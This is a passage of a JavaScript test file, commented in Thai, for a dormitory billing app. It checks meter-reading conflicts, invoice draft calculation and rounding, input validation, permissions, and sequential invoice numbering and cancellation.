  check('คิวเก่าส่งซ้ำเลขเดียวกับที่บันทึกแล้ว → ok ไม่เพิ่มประวัติ', [ms([{ room: '116', value: 160, base: base0 }]).ok, row('116').history.length], [true, 1]);
  // เลขในคิวที่เจ้าของเลือกเก็บต้องไม่หาย: "ใช้เลขในเครื่อง" → ส่งด้วย base ล่าสุดของระบบ + เหตุผล
  const useMine = ms([{ room: '116', value: 155, base: stale.conflict.updatedAt, reason: 'เลือกใช้เลขจากเครื่องที่ส่งค้าง' }]);
  check('เลือกใช้เลขในเครื่องหลังชน → บันทึก 155 มีประวัติ 2 รายการ', [useMine.ok, row('116').cur, row('116').history.length], [true, 155, 2]);
  // ห้องที่คิวส่งด้วย base ว่าง แต่ระหว่างนั้นมีแถวถูกสร้างแล้ว
  const q1 = ms([{ room: '117', type: 'ตั้งต้น', value: 10 }]);
  const live2 = ms([{ room: '117', value: 40 }]);
  const stale3 = ms([{ room: '117', value: 35 }]);
  check('แถวใหม่: บันทึกสดสร้างไปแล้ว คิวเก่า base ว่างเลขต่าง → conflict ไม่ทับ', [q1.ok, live2.ok, stale3.ok, !!stale3.conflict, row('117').cur], [true, true, false, true, 40]);
}
onCloudflare_ = _cfHost;

console.log('\n── B3 รูปที่อัปโหลดไว้ถูกลบไปแล้ว → ข้อความข้อผิดพลาดที่หน้าจับ ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const ms = (entries) => bs('billMeter.save', { entries: entries.map(e => Object.assign({ kind: 'ไฟ', month: '2029-02', type: 'ประจำเดือน', base: '' }, e)) }).data.results[0];
  api('room.save', { _key: adminKey, record: { room: '118', floor: 1, status: 'มีผู้เช่า', rent: 3000 } });
  ms([{ room: '118', type: 'ตั้งต้น', value: 10 }]);
  const gone = bs('billFile.save', { dataUrl: 'data:image/png;base64,' + Buffer.from('b3-gone').toString('base64') }).data.id;
  billBlobDelete_(gone);      // เหมือนเซิร์ฟเวอร์ล้างรูปกำพร้าไปแล้ว
  const r = ms([{ room: '118', value: 20, photo: gone }]);
  check('อ้างรูปที่ถูกลบ → ปฏิเสธด้วยข้อความ "ไม่พบรูปที่อ้างถึง" (หน้าเว็บจับข้อความนี้)', [r.ok, /ไม่พบรูปที่อ้างถึง/.test(r.error)], [false, true]);
  const r2 = ms([{ room: '118', value: 20 }]);
  check('ลองใหม่โดยไม่ส่งช่องรูป → บันทึกเลขได้', r2.ok, true);
}
onCloudflare_ = _cfHost;

console.log('\n── 1c-1. ใบแจ้งหนี้: ตาราง BillInvoices + ตัวคำนวณร่าง ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const setStatus = (room, status) => { const r = readRows_(SHEETS.ROOMS).filter(x => x.room === room)[0]; if (r) updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status, tenant: status === 'มีผู้เช่า' ? 'ผู้เช่า ' + room : '' })); };
  const MONTH = '2030-02', USE = '2030-01';
  const get = (m) => bs('billInv.get', { month: m || MONTH });
  const R = (room, m) => get(m).data.rooms.filter(r => r.room === room)[0];
  const ms = (entries) => bs('billMeter.save', { entries: entries.map(e => Object.assign({ kind: 'ไฟ', month: USE, type: 'ประจำเดือน', base: '' }, e)) });

  check('BillInvoices เป็นตาราง Cloudflare อย่างเดียว ไม่ซิงก์', [BILL_SHEETS.indexOf('BillInvoices') >= 0, syncable_('BillInvoices'), SCHEMA['BillInvoices'].length], [true, false, 25]);
  check('billInv.saveDraft นับเป็นคำสั่งเขียน (ต่อคิว + ต้องเป็นผู้แก้ไข)', [WRITE_ACTIONS.test('billInv.saveDraft'), MUTATING_ACTIONS.test('billInv.saveDraft'), WRITE_ACTIONS.test('billInv.get')], [true, true, false]);

  ['311', '312', '411', '315', '316'].forEach(r => setStatus(r, 'มีผู้เช่า'));
  setStatus('314', 'ว่าง');
  // 311: ค่าห้อง+เฟอร์นิเจอร์ · ไฟตามจริง 6.55 · น้ำเหมา 150
  bs('billRoom.save', { rooms: ['311'], patch: { rentRoom: 3000, rentFurniture: 500, elecMethod: 'คิดตามจริง', elecRate: 6.55, waterMethod: 'เหมาจ่ายรายเดือน', waterRate: 150 } });
  // 312: น้ำรายหัวแต่ไม่ใส่จำนวนคน
  bs('billRoom.save', { rooms: ['312'], patch: { rentRoom: 2800, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'เหมาจ่ายรายหัว', waterRate: 100 } });
  // 313: ไฟตามจริงแต่ไม่มีเลขมิเตอร์
  bs('billRoom.save', { rooms: ['411'], patch: { rentRoom: 2900, rentFurniture: 0, elecMethod: 'คิดตามจริง', elecRate: 7, waterMethod: 'ไม่เก็บ' } });
  // 315: ไม่เก็บไฟ/น้ำ + ค่าบริการมีรายการย่อย + ส่วนลด
  bs('billRoom.save', { rooms: ['315'], patch: { rentRoom: 3000, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } });
  // 316: ไม่ตั้งค่าห้อง (ไม่มีแถว BillRooms)
  readRows_(SHEETS.BILL_ROOMS).filter(x => x.room === '316').forEach(x => deleteRow_(SHEETS.BILL_ROOMS, x._row, x));
  const svc = bs('billService.save', { record: { name: 'ค่าส่วนกลาง', kind: 'ค่าบริการ', parts: JSON.stringify([{ name: 'ขยะ', amount: 30 }, { name: 'ลิฟต์', amount: 70 }]) } }).data;
  const dsc = bs('billService.save', { record: { name: 'ส่วนลดพิเศษ', kind: 'ส่วนลด', parts: '[]' } }).data;
  bs('billRoomService.save', { rooms: ['315'], serviceId: svc.id, amount: 100 });
  bs('billRoomService.save', { rooms: ['315'], serviceId: dsc.id, amount: 200 });
  // มิเตอร์ไฟรอบใช้งาน 2030-01 ของ 311 (118 หน่วย)
  ms([{ room: '311', type: 'ตั้งต้น', value: 4512 }, { room: '311', value: 4630 }]);

  const d = get().data;
  check('บิลเดือน 2030-02 ใช้ค่าไฟรอบ 2030-01', [d.month, d.usageMonth], [MONTH, USE]);
  check('ทุกห้องในทะเบียนอยู่ในผล เรียงตามชั้น', [d.rooms.length, d.rooms.map(r => r.floor).every((f, i, a) => i === 0 || a[i - 1] <= f)], [readRows_(SHEETS.ROOMS).length, true]);
  const r311 = R('311');
  check('311 พร้อมออก ผู้เช่าและชั้นถูก', [r311.status, r311.reasons, r311.tenant, r311.floor], ['พร้อมออก', [], 'ผู้เช่า 311', 3]);
  check('311 บรรทัด: ค่าห้อง/เฟอร์นิเจอร์แยก 2 บรรทัด + ไฟ + น้ำ ตามลำดับ', r311.lines.map(l => [l.key, l.kind, l.satang]), [['rent', 'rent', 300000], ['furniture', 'furniture', 50000], ['elec', 'elec', 77290], ['water', 'water', 15000]]);
  check('311 ป้ายบรรทัดแบบ Horga', r311.lines.map(l => l.label), ['ค่าเช่าห้อง 311 เดือน 02/2030', 'ค่าเฟอร์นิเจอร์ห้อง 311 เดือน 02/2030', 'ค่าไฟฟ้า เดือน 01/2030', 'ค่าน้ำประปา เดือน 01/2030']);
  const mrow = billMeterRound_('ไฟ', USE, ROLE.VIEWER).rooms.filter(x => x.room === '311')[0];
  check('ค่าไฟในบิล = ค่าไฟจาก billMeterRound_ รอบ 2030-01 (หน่วย 118)', [mrow.units, mrow.charge.satang, r311.lines[2].satang], [118, 77290, 77290]);
  check('รายละเอียดค่าไฟบอกเลขก่อน→หลัง หน่วย และอัตรา', /4512 → 4630 \(118 หน่วย\)/.test(r311.lines[2].detail) && /6\.55/.test(r311.lines[2].detail), true);
  check('ปัดยอดรวมขึ้นเป็นบาทเต็ม: 4422.90 → 4423.00', [r311.subtotal, r311.roundAdjust, r311.total], [442290, 10, 442300]);

  const r312 = R('312');
  check('312 ค่าน้ำรายหัวแต่ไม่มีจำนวนคน → ไม่สมบูรณ์ + เหตุผลภาษาไทย', [r312.status, r312.reasons.some(x => /รายหัว.*จำนวนคน/.test(x)), r312.lines.some(l => l.kind === 'water')], ['ไม่สมบูรณ์', true, false]);
  bs('billRoom.save', { rooms: ['312'], patch: { persons: 2 } });
  check('312 ใส่จำนวนคน 2 → น้ำ 200.00 พร้อมออก', [R('312').status, R('312').lines.filter(l => l.kind === 'water').map(l => l.satang)], ['พร้อมออก', [20000]]);
  const r411 = R('411');
  check('411 ไม่มีเลขมิเตอร์ → ไม่สมบูรณ์ "ยังไม่ได้จดเลขมิเตอร์ไฟ"', [r411.status, r411.reasons, r411.lines.map(l => l.kind)], ['ไม่สมบูรณ์', ['ยังไม่ได้จดเลขมิเตอร์ไฟ'], ['rent']]);
  ms([{ room: '411', type: 'ตั้งต้น', value: 900 }]);
  check('411 มีเลขตั้งต้นแต่ยังไม่จดเลขรอบนี้ → ยังไม่สมบูรณ์', R('411').status, 'ไม่สมบูรณ์');
  const r316 = R('316');
  check('316 ไม่ได้ตั้งค่าห้อง → ไม่สมบูรณ์', [r316.status, r316.reasons.length, r316.lines.length], ['ไม่สมบูรณ์', 1, 0]);
  const r314 = R('314');
  check('314 ห้องว่าง → ไม่มีบรรทัด ไม่มียอด', [r314.status, r314.occupied, r314.lines, r314.total], ['ห้องว่าง', false, [], 0]);
  const r315 = R('315');
  check('315 ค่าบริการแบ่งรายการย่อย 30/70 + ส่วนลดติดลบ', r315.lines.map(l => [l.kind, l.label, l.satang]),
    [['rent', 'ค่าเช่าห้อง 315 เดือน 02/2030', 300000], ['service', 'ค่าส่วนกลาง · ขยะ', 3000], ['service', 'ค่าส่วนกลาง · ลิฟต์', 7000], ['discount', 'ส่วนลดพิเศษ', -20000]]);
  check('315 ยอดรวม 2900.00', [r315.status, r315.subtotal, r315.total, r315.roundAdjust], ['พร้อมออก', 290000, 290000, 0]);
  // ปิดการใช้ค่าบริการ → ไม่ขึ้นบิล
  bs('billService.save', { record: { id: dsc.id, active: false } });
  check('ปิดส่วนลด → ไม่ขึ้นบิล', R('315').lines.map(l => l.kind), ['rent', 'service', 'service']);
  bs('billService.save', { record: { id: dsc.id, active: true } });

  // รายการที่เจ้าของเพิ่ม
  const sv = (extras, note, room, as) => (as || bs)('billInv.saveDraft', { month: MONTH, room: room || '311', extras, note });
  const ok1 = sv([{ kind: 'extra', label: 'ค่าซ่อมก๊อกน้ำ', amount: '120.50' }, { kind: 'discount', label: 'ส่วนลดจ่ายเร็ว', amount: 50 }, { kind: 'carry', label: 'ยอดค้างยกมา', amount: 300 }], ' ชำระผ่อน ');
  check('บันทึกร่างสำเร็จ คืนผลคำนวณใหม่', ok1.ok, true);
  const x311 = R('311');
  check('รายการเพิ่มต่อท้ายบรรทัดอัตโนมัติ ส่วนลดเป็นลบ', x311.lines.slice(4).map(l => [l.key, l.kind, l.label, l.satang]), [['extra-0', 'extra', 'ค่าซ่อมก๊อกน้ำ', 12050], ['extra-1', 'discount', 'ส่วนลดจ่ายเร็ว', -5000], ['extra-2', 'carry', 'ยอดค้างยกมา', 30000]]);
  check('ยอดรวมหลังเพิ่ม: 4422.90+120.50-50+300 = 4793.40 → ปัดเป็น 4794.00', [x311.subtotal, x311.roundAdjust, x311.total], [442290 + 12050 - 5000 + 30000, 60, 479400]);
  check('หมายเหตุถูกตัดช่องว่าง + มีแถวร่างเดียว ไม่มีเลขเอกสาร', [x311.note, x311.invoice.status, x311.invoice.docNo, readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '311' && r.month === MONTH).length], ['ชำระผ่อน', 'ร่าง', '', 1]);
  sv([{ kind: 'extra', label: 'แก้ใหม่', amount: 10 }]);
  check('บันทึกซ้ำแก้แถวเดิม ไม่เพิ่มแถว · history เพิ่ม', [readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '311' && r.month === MONTH).length, JSON.parse(readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '311')[0].history).length, R('311').lines.length], [1, 2, 5]);
  check('ส่งเฉพาะหมายเหตุ ไม่แตะรายการเพิ่ม', (sv(undefined, 'โน้ตใหม่'), [R('311').note, R('311').lines.length]), ['โน้ตใหม่', 5]);
  // ตรวจข้อมูลที่รับเข้า
  const bad = (extras, rx, room) => { const r = sv(extras, undefined, room); return r.ok === false && rx.test(r.error); };
  check('ชื่อรายการว่าง → ปฏิเสธ', bad([{ kind: 'extra', label: '  ', amount: 1 }], /ชื่อรายการ/), true);
  check('ชื่อรายการเกิน 100 ตัว → ปฏิเสธ', bad([{ kind: 'extra', label: 'ก'.repeat(101), amount: 1 }], /ยาวเกินไป/), true);
  check('ประเภทไม่รู้จัก → ปฏิเสธ', bad([{ kind: 'fee', label: 'x', amount: 1 }], /ประเภท/), true);
  check('จำนวนเงินทศนิยมเกิน 2 ตำแหน่ง → ปฏิเสธ', bad([{ kind: 'extra', label: 'x', amount: 1.234 }], /ทศนิยม/), true);
  check('จำนวนเงิน 0 / ติดลบ / ว่าง / ตัวอักษร → ปฏิเสธ', [0, -5, '', 'abc'].map(a => bad([{ kind: 'extra', label: 'x', amount: a }], /จำนวนเงิน/)), [true, true, true, true]);
  check('เกิน 20 รายการ → ปฏิเสธ', bad(Array.from({ length: 21 }, (_, i) => ({ kind: 'extra', label: 'x' + i, amount: 1 })), /ไม่เกิน 20/), true);
  check('รับครบ 20 รายการได้', sv(Array.from({ length: 20 }, (_, i) => ({ kind: 'extra', label: 'x' + i, amount: 1 }))).ok, true);
  check('extras ไม่ใช่รายการ → ปฏิเสธ', sv('abc').ok, false);
  check('ห้องว่าง/ไม่มีในทะเบียน → ปฏิเสธ', [bad([{ kind: 'extra', label: 'x', amount: 1 }], /ไม่มีผู้เช่า/, '314'), bad([{ kind: 'extra', label: 'x', amount: 1 }], /ไม่พบห้อง/, '999')], [true, true]);
  check('ผิดรูปแบบเดือน → ปฏิเสธ', bs('billInv.saveDraft', { month: '2030-13', room: '311', extras: [] }).ok, false);
  check('ปฏิเสธแล้วร่างเดิมยังอยู่ (20 รายการ)', R('311').lines.length, 24);
  sv([]);
  check('ล้างรายการเพิ่ม → กลับเหลือ 4 บรรทัด', R('311').lines.length, 4);
  check('ห้องที่ยังไม่มีแถว + ไม่มีอะไรจะเก็บ → ไม่สร้างแถวเปล่า', [sv([], '', '312').ok, readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '312').length], [true, 0]);
  // สิทธิ์
  check('ผู้ดู: ดูได้ canEdit=false · บันทึกร่างไม่ได้', [vs('billInv.get', { month: MONTH }).ok, vs('billInv.get', { month: MONTH }).data.canEdit, sv([], 'x', '311', vs).ok], [true, false, false]);
  check('ผู้ดูแล: canEdit=true', get().data.canEdit, true);
  check('เดือนผิดรูปแบบ → ok:false', bs('billInv.get', { month: 'abc' }).ok, false);

  // บิลที่ออกแล้ว → คืนสำเนาเดิม ไม่คำนวณใหม่
  const snap = [{ key: 'rent', kind: 'rent', label: 'ค่าเช่าห้อง 316 เดือน 02/2030', detail: '', satang: 111100 }];
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-snap', month: MONTH, room: '316', tenant: 'ผู้เช่าเก่า', status: 'ออกแล้ว', docNo: 'INV203002000001', issueDate: '2030-01-31', dueDate: '2030-02-10',
    lines: JSON.stringify(snap), extras: '[]', note: '', subtotal: 111100, roundAdjust: 0, total: 111100, issuedBy: 'x', issuedAt: '2030-02-28T00:00:00.000Z', history: '[]', updatedAt: '2030-02-28T00:00:00.000Z' });
  const s316 = R('316');
  check('บิลออกแล้ว: คืนสำเนาเดิม (บรรทัด ยอด ผู้เช่าตอนออก เลขที่)', [s316.status, s316.lines, s316.total, s316.tenant, s316.invoice.docNo, s316.reasons], ['ออกแล้ว', snap, 111100, 'ผู้เช่าเก่า', 'INV203002000001', []]);
  check('บิลออกแล้ว แก้ร่างไม่ได้', (r => [r.ok, /ออกแล้ว/.test(r.error)])(sv([{ kind: 'extra', label: 'x', amount: 1 }], undefined, '316')), [false, true]);
  check('สรุปเดือน: นับออกแล้ว/พร้อม/ไม่สมบูรณ์/ว่าง', (s => [s.issued, s.vacant > 0, s.ready > 0, s.incomplete > 0])(get().data.summary), [1, true, true, true]);
  // ยกเลิกแล้ว → คำนวณร่างใหม่ และสร้างแถวร่างใหม่ ไม่ทับแถวยกเลิก
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-cx', month: MONTH, room: '315', tenant: 'ผู้เช่า 315', status: 'ยกเลิก', docNo: 'INV203002000002', lines: '[]', extras: '[]', total: 5, cancelReason: 'ทดสอบ', history: '[]' });
  check('บิลยกเลิก: ไม่นับเป็นบิลใช้งาน → คำนวณสด invoice=null', [R('315').status, R('315').invoice], ['พร้อมออก', null]);
  sv([{ kind: 'extra', label: 'ค่าใหม่', amount: 5 }], undefined, '315');
  check('บันทึกร่างหลังยกเลิก → แถวใหม่ แถวยกเลิกคงเดิม', [readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '315' && r.month === MONTH).map(r => r.status).sort(), R('315').invoice.status, R('315').invoice.id !== 'BI-cx'], [['ยกเลิก', 'ร่าง'], 'ร่าง', true]);

  // วันออกบิล / ครบกำหนด / เตือนห่าง < 3 วัน
  bs('billBuilding.save', { values: { bill_issue_day: '31', bill_due_day: '10' } });
  const d0 = get().data;
  check('บิล 2030-02 ออกวันที่ 31 ของเดือนก่อน (31/1) ครบกำหนด 10 ของเดือนบิล ไม่เตือน', [d0.issueDate, d0.dueDate, d0.dueGapDays, d0.dueGapWarning], ['2030-01-31', '2030-02-10', 10, '']);
  check('บิล ธ.ค. → ออกวันสุดท้ายของ พ.ย. (30) · ข้ามปี: บิล ม.ค. 2031 ออก 31/12', [get('2030-12').data, get('2031-01').data].map(x => [x.issueDate, x.dueDate]), [['2030-11-30', '2030-12-10'], ['2030-12-31', '2031-01-10']]);
  bs('billBuilding.save', { values: { bill_due_day: '2' } });
  const dd = get().data;
  check('ครบกำหนดวันที่ 2 → ห่าง 2 วัน → เตือน (ไม่บล็อก ยังเรียกดูได้)', [dd.dueDate, dd.dueGapDays, /เพียง 2 วัน/.test(dd.dueGapWarning), dd.warnings.indexOf(dd.dueGapWarning) >= 0], ['2030-02-02', 2, true, true]);
  bs('billBuilding.save', { values: { bill_due_day: '10', bill_issue_day: '1' } });
  check('ออกบิลวันที่ 1 → ห่าง 40 วัน (2030-01-01 → 2030-02-10) ไม่เตือน', [get().data.issueDate, get().data.dueGapDays, get().data.dueGapWarning], ['2030-01-01', 40, '']);
  bs('billBuilding.save', { values: { bill_issue_day: '31' } });
  // การปัดเศษ
  bs('billBuilding.save', { values: { bill_round_total: 'ไม่ปัด' } });
  check('ไม่ปัด → ยอดรวม = ยอดก่อนปัด', (x => [x.roundAdjust, x.total === x.subtotal])(R('311')), [0, true]);
  bs('billBuilding.save', { values: { bill_round_total: 'ปัดทุกรายการขึ้น' } });
  check('ปัดทุกรายการขึ้น → ค่าไฟ 772.90 → 773.00 และยอดรวมเท่าผลรวมบรรทัด', (x => [x.lines[2].satang, x.lines[2].rawSatang, x.total === x.lines.reduce((a, l) => a + l.satang, 0)])(R('311')), [77300, 77290, true]);
  bs('billBuilding.save', { values: { bill_round_total: 'ปัดยอดรวมขึ้นเป็นบาทเต็ม' } });
  check('ค่าน้ำรวมที่จะเก็บอยู่ในผล waterCheck', typeof get().data.waterCheck.expectedSatang, 'number');
  check('Apps Script: ใช้ไม่ได้ (ข้อความชัดเจน)', (() => { onCloudflare_ = _cfHost; const r = bs('billInv.get', { month: MONTH }); onCloudflare_ = () => true; return [r.ok, /Cloudflare/.test(r.error || '')]; })(), [false, true]);
}
onCloudflare_ = _cfHost;

console.log('\n── 1c-1b. ร่างบิล: ค่าบริการที่ถูกปิด · ยอด 0 · เพดาน · หมายเหตุหลายบรรทัด · ชนกัน ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const MONTH = '2030-02';
  const get = () => bs('billInv.get', { month: MONTH });
  const R = (room) => get().data.rooms.filter(r => r.room === room)[0];
  const sv = (room, extras, note, base) => bs('billInv.saveDraft', { month: MONTH, room, extras, note, base });
  const svc = readRows_(SHEETS.BILL_SERVICES).filter(s => s.name === 'ค่าส่วนกลาง')[0];
  bs('billService.save', { record: { id: svc.id, active: false } });
  check('ผูกค่าบริการที่ถูกปิด → ไม่สมบูรณ์ + เหตุผลบอกชื่อ', [R('315').status, R('315').reasons.some(x => /ถูกปิดหรือลบ: ค่าส่วนกลาง — แก้ที่ตั้งค่าหอพักก่อน/.test(x))], ['ไม่สมบูรณ์', true]);
  bs('billService.save', { record: { id: svc.id, active: true } });
  const ghost = insertRow_(SHEETS.BILL_ROOM_SERVICES, { id: '315|SVC-GONE', room: '315', serviceId: 'SVC-GONE', amount: 50 });
  check('ผูกค่าบริการที่ถูกลบ → ไม่สมบูรณ์ + เหตุผลบอกรหัส', [R('315').status, R('315').reasons.some(x => /ถูกปิดหรือลบ: SVC-GONE/.test(x))], ['ไม่สมบูรณ์', true]);
  deleteRow_(SHEETS.BILL_ROOM_SERVICES, ghost._row, ghost);
  check('ผูกถูกต้องแล้ว → พร้อมออก', R('315').status, 'พร้อมออก');
  // เครื่องหมายส่วนลดไม่ติดลบซ้ำแม้ยอดในตารางเป็นลบ
  const dsc = readRows_(SHEETS.BILL_SERVICES).filter(s => s.name === 'ส่วนลดพิเศษ')[0];
  const link = readRows_(SHEETS.BILL_ROOM_SERVICES).filter(r => r.room === '315' && r.serviceId === dsc.id)[0];
  updateRow_(SHEETS.BILL_ROOM_SERVICES, link._row, Object.assign({}, link, { amount: -200 }));
  check('ส่วนลดที่ยอดเก็บเป็นลบ → ยังหัก 200 ครั้งเดียว', R('315').lines.filter(l => l.kind === 'discount').map(l => l.satang), [-20000]);
  updateRow_(SHEETS.BILL_ROOM_SERVICES, readRows_(SHEETS.BILL_ROOM_SERVICES).filter(r => r.room === '315' && r.serviceId === dsc.id)[0]._row, Object.assign({}, link, { amount: 200 }));
  // ยอด 0 / ติดลบ
  sv('315', [{ kind: 'discount', label: 'หักหมด', amount: 2900 }]);
  const z = R('315');
  check('ยอดรวม 0 → ยังพร้อมออก แต่มีคำเตือนของห้องและของตึก', [z.total, z.status, z.warnings, get().data.warnings.some(w => /ห้อง 315: ยอดรวมเป็น 0/.test(w))], [0, 'พร้อมออก', ['ยอดรวมเป็น 0 บาท'], true]);
  sv('315', [{ kind: 'discount', label: 'หักเกิน', amount: 3000 }]);
  check('ยอดรวมติดลบ → ไม่สมบูรณ์', [R('315').status, R('315').reasons.some(x => /ติดลบ/.test(x))], ['ไม่สมบูรณ์', true]);
  sv('315', []);
  // เพดานจำนวนเงิน
  check('เพดาน 10,000,000 บาทต่อรายการ: รับ 10000000 · ปฏิเสธ 10000000.01', [sv('311', [{ kind: 'extra', label: 'ใหญ่', amount: 10000000 }]).ok, (r => [r.ok, /ไม่เกิน 10,000,000\.00 บาท/.test(r.error)])(sv('311', [{ kind: 'extra', label: 'ใหญ่', amount: 10000000.01 }]))], [true, [false, true]]);
  // หมายเหตุหลายบรรทัด
  sv('311', [], 'บรรทัด1  \r\n\r\n\r\n\r\nบรรทัด2 \n  ');
  check('หมายเหตุเก็บการขึ้นบรรทัด ตัดท้าย/ย่อบรรทัดว่างเกิน', R('311').note, 'บรรทัด1\n\nบรรทัด2');
  check('หมายเหตุเกิน 500 ตัว → ปฏิเสธ', sv('311', undefined, 'ก'.repeat(501)).ok, false);
  // ชนกัน
  const base0 = R('311').invoice.updatedAt;
  const tick = () => { const t0 = Date.now(); while (Date.now() - t0 < 5); };
  tick(); sv('311', [], 'ฉบับของคนแรก', base0);
  const before = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '311' && r.month === MONTH)[0];
  const c = sv('311', [{ kind: 'extra', label: 'ของคนสอง', amount: 5 }], 'ฉบับคนสอง', base0).data;
  const after = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '311' && r.month === MONTH)[0];
  check('base เก่า → conflict ไม่เขียน ส่งข้อมูลปัจจุบันกลับ', [c.conflict, c.current.note, after.updatedAt === before.updatedAt, after.extras === before.extras], [true, 'ฉบับของคนแรก', true, true]);
  check('base ใหม่ล่าสุด → บันทึกได้', sv('311', [], 'ฉบับคนสอง', R('311').invoice.updatedAt).data.conflict, undefined);
  check('ห้องที่ยังไม่มีแถว: base ว่างผ่าน · base ไม่ว่างชน', [sv('312', [{ kind: 'extra', label: 'x', amount: 1 }], '', '').ok, sv('312', [], '', 'ผิด').data.conflict, sv('314', [], '', '').ok], [true, true, false]);
}
onCloudflare_ = _cfHost;

console.log('\n── 1c-2. ออกบิล: เลขเอกสาร · snapshot · ยกเลิก ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  saveUser_({ username: 'invedit', name: 'คนออกบิล', role: 'แก้ไขได้', password: 'TestPass#2026' }, 'ผู้ดูแล');
  const edSes = api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session;
  const ed = (action, p) => api(action, Object.assign({ _session: edSes }, p || {}));
  const M3 = '2031-03', M4 = '2031-04', M5 = '2031-05';
  const rooms = (m) => bs('billInv.get', { month: m }).data.rooms;
  const R = (room, m) => rooms(m).filter(r => r.room === room)[0];
  const expectOf = (m, list) => { const e = {}; rooms(m).forEach(r => { if (list.indexOf(r.room) >= 0) e[r.room] = r.total; }); return e; };
  const issue = (m, list, as) => (as || bs)('billInv.issue', { month: m, rooms: list, expect: expectOf(m, list) });
  const rowsOf = (m, room) => readRows_(SHEETS.BILL_INVOICES).filter(r => r.month === m && (!room || r.room === room));
  const ms = (entries) => bs('billMeter.save', { entries: entries });
  bs('billBuilding.save', { values: { bill_issue_day: '31', bill_due_day: '10', bill_inv_horga_last: '' } });
  ms([{ room: '311', kind: 'ไฟ', month: '2031-02', type: 'ประจำเดือน', value: 4730, base: '' }]);

  check('ออกบิล/ยกเลิกนับเป็นคำสั่งเขียน · ออกบิลต้องเป็นผู้แก้ไข · ยกเลิกต้องเป็นผู้ดูแล',
    [WRITE_ACTIONS.test('billInv.issue'), WRITE_ACTIONS.test('billInv.cancel'), MUTATING_ACTIONS.test('billInv.issue'), ADMIN_ONLY_ACTIONS.test('billInv.cancel'), ADMIN_ONLY_ACTIONS.test('billInv.issue')], [true, true, true, true, false]);
  check('ไม่มีคำสั่งลบบิล', Object.keys(API_ROUTES).filter(k => /^billInv\./.test(k)).sort(), ['billInv.cancel', 'billInv.doc', 'billInv.get', 'billInv.issue', 'billInv.markSent', 'billInv.saveDraft', 'billInv.setLate']);

  // เลขเอกสาร
  const i1 = issue(M3, ['311']).data;
  check('ออกบิลห้อง 311: เลข INV + ปีเดือนบิล + ลำดับ 6 หลัก', [i1.results[0].ok, i1.results[0].docNo], [true, 'INV203103000001']);
  const a311 = R('311', M3);
  check('แถวบิลเก็บสำเนา: สถานะ เลข วันที่ ยอด ผู้เช่า ผู้ออก', [a311.status, a311.invoice.docNo, a311.invoice.issueDate, a311.invoice.dueDate, a311.total, a311.tenant, a311.invoice.issuedBy !== undefined], ['ออกแล้ว', 'INV203103000001', '2031-02-28', '2031-03-10', 430500, 'ผู้เช่า 311', true]);
  const i2 = issue(M3, ['315', '312']).data;
  check('หลายห้อง: เลขเรียงตามลำดับห้อง (312 ก่อน 315) ไม่ขาดไม่ซ้ำ', i2.results.map(r => [r.room, r.docNo]), [['312', 'INV203103000002'], ['315', 'INV203103000003']]);
  const bad = issue(M3, ['316', '411']).data.results;
  check('บิลไม่สมบูรณ์ → ปฏิเสธ พร้อมเหตุผลภาษาไทย และไม่ใช้เลข', [bad.every(r => !r.ok), /ออกบิลไม่ได้/.test(bad[0].error), bad[0].reasons.length > 0, rowsOf(M3).filter(r => r.docNo).length], [true, true, true, 3]);
  check('ออกซ้ำห้องที่ออกแล้ว → ปฏิเสธ บอกเลขเดิม', (r => [r.ok, /INV203103000001/.test(r.error)])(issue(M3, ['311']).data.results[0]), [false, true]);
  check('ห้องไม่มีในทะเบียน → error ทั้งคำสั่ง · ไม่เลือกห้อง → error', [issue(M3, ['999']).ok, issue(M3, []).ok], [false, false]);
  const readyNow = rooms(M3).filter(r => r.status === 'พร้อมออก').map(r => r.room);
  const all = issue(M3, readyNow).data;
  const nos = all.results.map(r => r.docNo);
  check('ออกทุกห้องที่พร้อม: ทุกรายการสำเร็จ เลขต่อจากเดิมเรียงกัน', [all.results.every(r => r.ok), nos.every((n, i) => n === 'INV2031030000' + String(4 + i).padStart(2, '0'))], [true, true]);
  check('หลังออกทั้งหมด ไม่เหลือห้อง "พร้อมออก"', rooms(M3).filter(r => r.status === 'พร้อมออก').length, 0);
  check('เลขที่ทุกใบของเดือนไม่ซ้ำและเรียงต่อเนื่อง 1..N', (n => rowsOf(M3).filter(r => r.docNo).map(r => Number(r.docNo.slice(-6))).sort((a, b) => a - b).every((x, i) => x === i + 1))(0), true);
  // เริ่มใหม่ทุกเดือน
  const m4 = issue(M4, ['315']).data.results[0];
  check('เดือนใหม่เริ่ม 000001', m4.docNo, 'INV203104000001');
  // เลขจาก Horga
  check('ค่าตั้งเลข Horga: ผิดรูปแบบ/เดือน 13 ถูกปฏิเสธ · ว่างรับได้', ['INV20310500004', 'inv203105000041', 'INV203113000001', 'INV2031050000411'].map(v => bs('billBuilding.save', { values: { bill_inv_horga_last: v } }).ok).concat([bs('billBuilding.save', { values: { bill_inv_horga_last: '' } }).ok]), [false, false, false, false, true]);
  check('ตั้งเลข Horga INV203105000041 ได้', bs('billBuilding.save', { values: { bill_inv_horga_last: 'INV203105000041' } }).ok, true);
  check('เดือนเดียวกับค่าตั้ง → ต่อจาก 42', issue(M5, ['315']).data.results[0].docNo, 'INV203105000042');
